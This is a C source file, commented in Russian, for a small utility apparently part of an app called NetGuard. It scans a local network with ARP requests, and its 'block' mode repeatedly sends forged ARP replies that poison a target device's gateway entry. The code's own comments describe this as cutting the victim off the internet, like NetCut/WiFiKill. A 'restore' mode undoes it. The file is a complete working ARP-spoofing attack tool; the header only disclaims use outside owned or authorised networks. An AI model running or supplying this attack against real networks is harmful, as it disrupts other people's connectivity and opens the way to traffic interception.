/*
 * arp_tool — служебная утилита для NetGuard.
 * Режимы:
 *   scan    <iface> <start_ip> <end_ip>                                  — ARP-скан диапазона
 *   block   <iface> <target_ip> <target_mac> <gateway_ip>                — "отключить" устройство
 *   restore <iface> <target_ip> <target_mac> <gateway_ip> <gateway_mac>  — вернуть связь
 *
 * Требует root (raw socket AF_PACKET). Использовать только в сети, которой вы
 * владеете или имеете явное разрешение тестировать.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <linux/if_packet.h> /* заменяет netpacket/packet.h — его нет в Android NDK (bionic) */
#include <linux/if_ether.h>
#include <arpa/inet.h>

typedef struct {
    unsigned char dst_mac[6];
    unsigned char src_mac[6];
    unsigned short eth_type;
    unsigned short htype;
    unsigned short ptype;
    unsigned char hlen;
    unsigned char plen;
    unsigned short opcode;
    unsigned char sender_mac[6];
    unsigned char sender_ip[4];
    unsigned char target_mac[6];
    unsigned char target_ip[4];
} __attribute__((packed)) arp_packet_t;

static volatile int g_running = 1;
static void on_signal(int sig) { (void)sig; g_running = 0; }

static int get_if_index(int sock, const char *iface) {
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
    if (ioctl(sock, SIOCGIFINDEX, &ifr) < 0) return -1;
    return ifr.ifr_ifindex;
}

static int get_if_mac(int sock, const char *iface, unsigned char *mac) {
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
    if (ioctl(sock, SIOCGIFHWADDR, &ifr) < 0) return -1;
    memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
    return 0;
}

static int get_if_ip(int sock, const char *iface, unsigned char *ip) {
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
    ifr.ifr_addr.sa_family = AF_INET;
    if (ioctl(sock, SIOCGIFADDR, &ifr) < 0) return -1;
    struct sockaddr_in *sin = (struct sockaddr_in *)&ifr.ifr_addr;
    memcpy(ip, &sin->sin_addr, 4);
    return 0;
}

static int open_raw(int ifindex) {
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) return -1;
    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = ifindex;
    sll.sll_protocol = htons(ETH_P_ARP);
    if (bind(sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
        close(sock);
        return -1;
    }
    return sock;
}

static void build_arp(arp_packet_t *pkt, const unsigned char *src_mac, const unsigned char *src_ip,
                       const unsigned char *dst_mac, const unsigned char *dst_ip,
                       const unsigned char *eth_dst, unsigned short opcode) {
    memset(pkt, 0, sizeof(*pkt));
    memcpy(pkt->dst_mac, eth_dst, 6);
    memcpy(pkt->src_mac, src_mac, 6);
    pkt->eth_type = htons(ETH_P_ARP);
    pkt->htype = htons(1);
    pkt->ptype = htons(ETH_P_IP);
    pkt->hlen = 6;
    pkt->plen = 4;
    pkt->opcode = htons(opcode);
    memcpy(pkt->sender_mac, src_mac, 6);
    memcpy(pkt->sender_ip, src_ip, 4);
    memcpy(pkt->target_mac, dst_mac, 6);
    memcpy(pkt->target_ip, dst_ip, 4);
}

static void send_arp(int sock, int ifindex, const arp_packet_t *pkt) {
    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = ifindex;
    sll.sll_halen = 6;
    sll.sll_protocol = htons(ETH_P_ARP);
    memcpy(sll.sll_addr, pkt->dst_mac, 6);
    sendto(sock, pkt, sizeof(*pkt), 0, (struct sockaddr *)&sll, sizeof(sll));
}

static int cmd_scan(const char *iface, const char *start_ip, const char *end_ip) {
    int tmp = socket(AF_INET, SOCK_DGRAM, 0);
    if (tmp < 0) { perror("socket"); return 1; }
    int ifindex = get_if_index(tmp, iface);
    unsigned char my_mac[6], my_ip[4];
    if (ifindex < 0 || get_if_mac(tmp, iface, my_mac) < 0 || get_if_ip(tmp, iface, my_ip) < 0) {
        fprintf(stderr, "iface error: %s\n", iface);
        close(tmp);
        return 1;
    }
    close(tmp);

    int sock = open_raw(ifindex);
    if (sock < 0) { perror("raw socket (нужен root)"); return 1; }

    unsigned int start = ntohl(inet_addr(start_ip));
    unsigned int end = ntohl(inet_addr(end_ip));
    unsigned char bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    unsigned char zero_mac[6] = {0,0,0,0,0,0};

    for (unsigned int ipn = start; ipn <= end; ipn++) {
        unsigned char target_ip[4];
        unsigned int be = htonl(ipn);
        memcpy(target_ip, &be, 4);
        arp_packet_t pkt;
        build_arp(&pkt, my_mac, my_ip, zero_mac, target_ip, bcast, 1 /* ARP request */);
        send_arp(sock, ifindex, &pkt);
        usleep(1500);
    }

    struct timeval tv = {1, 500000};
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    time_t deadline = time(NULL) + 2;
    unsigned char buf[128];
    while (time(NULL) < deadline) {
        ssize_t n = recv(sock, buf, sizeof(buf), 0);
        if (n >= (ssize_t)sizeof(arp_packet_t)) {
            arp_packet_t *reply = (arp_packet_t *)buf;
            if (ntohs(reply->opcode) == 2 /* ARP reply */) {
                char ipstr[INET_ADDRSTRLEN];
                struct in_addr a;
                memcpy(&a, reply->sender_ip, 4);
                inet_ntop(AF_INET, &a, ipstr, sizeof(ipstr));
                printf("%s %02x:%02x:%02x:%02x:%02x:%02x\n", ipstr,
                       reply->sender_mac[0], reply->sender_mac[1], reply->sender_mac[2],
                       reply->sender_mac[3], reply->sender_mac[4], reply->sender_mac[5]);
                fflush(stdout);
            }
        }
    }
    close(sock);
    return 0;
}

static void parse_mac(const char *s, unsigned char *mac) {
    sscanf(s, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
           &mac[0], &mac[1], &mac[2], &mac[3], &mac[4], &mac[5]);
}

/* Говорим target_ip, что gateway_ip находится по fake_mac. Форвардинг не включаем —
 * трафик жертвы уходит в никуда, т.е. устройство теряет интернет (как в NetCut/WiFiKill). */
static int cmd_arp_update(const char *iface, const char *target_ip_s, const char *target_mac_s,
                           const char *gateway_ip_s, const char *fake_mac_s, int loop) {
    int tmp = socket(AF_INET, SOCK_DGRAM, 0);
    int ifindex = get_if_index(tmp, iface);
    close(tmp);
    if (ifindex < 0) { fprintf(stderr, "iface error\n"); return 1; }

    int sock = open_raw(ifindex);
    if (sock < 0) { perror("raw socket (нужен root)"); return 1; }

    unsigned char target_mac[6], fake_mac[6];
    parse_mac(target_mac_s, target_mac);
    parse_mac(fake_mac_s, fake_mac);
    unsigned char target_ip[4], gw_ip[4];
    struct in_addr tmp_addr;
    inet_pton(AF_INET, target_ip_s, &tmp_addr); memcpy(target_ip, &tmp_addr, 4);
    inet_pton(AF_INET, gateway_ip_s, &tmp_addr); memcpy(gw_ip, &tmp_addr, 4);

    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);

    do {
        arp_packet_t pkt;
        build_arp(&pkt, fake_mac, gw_ip, target_mac, target_ip, target_mac, 2 /* ARP reply */);
        send_arp(sock, ifindex, &pkt);
        if (loop) sleep(2);
    } while (loop && g_running);

    close(sock);
    return 0;
}

int main(int argc, char **argv) {
    if (argc < 3) {
        fprintf(stderr,
            "Использование:\n"
            "  %s <iface> scan <start_ip> <end_ip>\n"
            "  %s <iface> block <target_ip> <target_mac> <gateway_ip>\n"
            "  %s <iface> restore <target_ip> <target_mac> <gateway_ip> <gateway_mac>\n",
            argv[0], argv[0], argv[0]);
        return 1;
    }
    const char *iface = argv[1];
    const char *cmd = argv[2];

    if (strcmp(cmd, "scan") == 0 && argc == 5) {
        return cmd_scan(iface, argv[3], argv[4]);
    } else if (strcmp(cmd, "block") == 0 && argc == 6) {
        int tmp = socket(AF_INET, SOCK_DGRAM, 0);
        unsigned char my_mac[6];
        get_if_mac(tmp, iface, my_mac);
        close(tmp);
        char my_mac_s[18];
        snprintf(my_mac_s, sizeof(my_mac_s), "%02x:%02x:%02x:%02x:%02x:%02x",
                 my_mac[0], my_mac[1], my_mac[2], my_mac[3], my_mac[4], my_mac[5]);
        return cmd_arp_update(iface, argv[3], argv[4], argv[5], my_mac_s, 1);
    } else if (strcmp(cmd, "restore") == 0 && argc == 7) {
        int ok = 0;
        for (int i = 0; i < 5 && g_running; i++) {
            ok = cmd_arp_update(iface, argv[3], argv[4], argv[5], argv[6], 0);
            usleep(300000);
        }
        return ok;
    }

    fprintf(stderr, "Неверные аргументы\n");
    return 1;
}
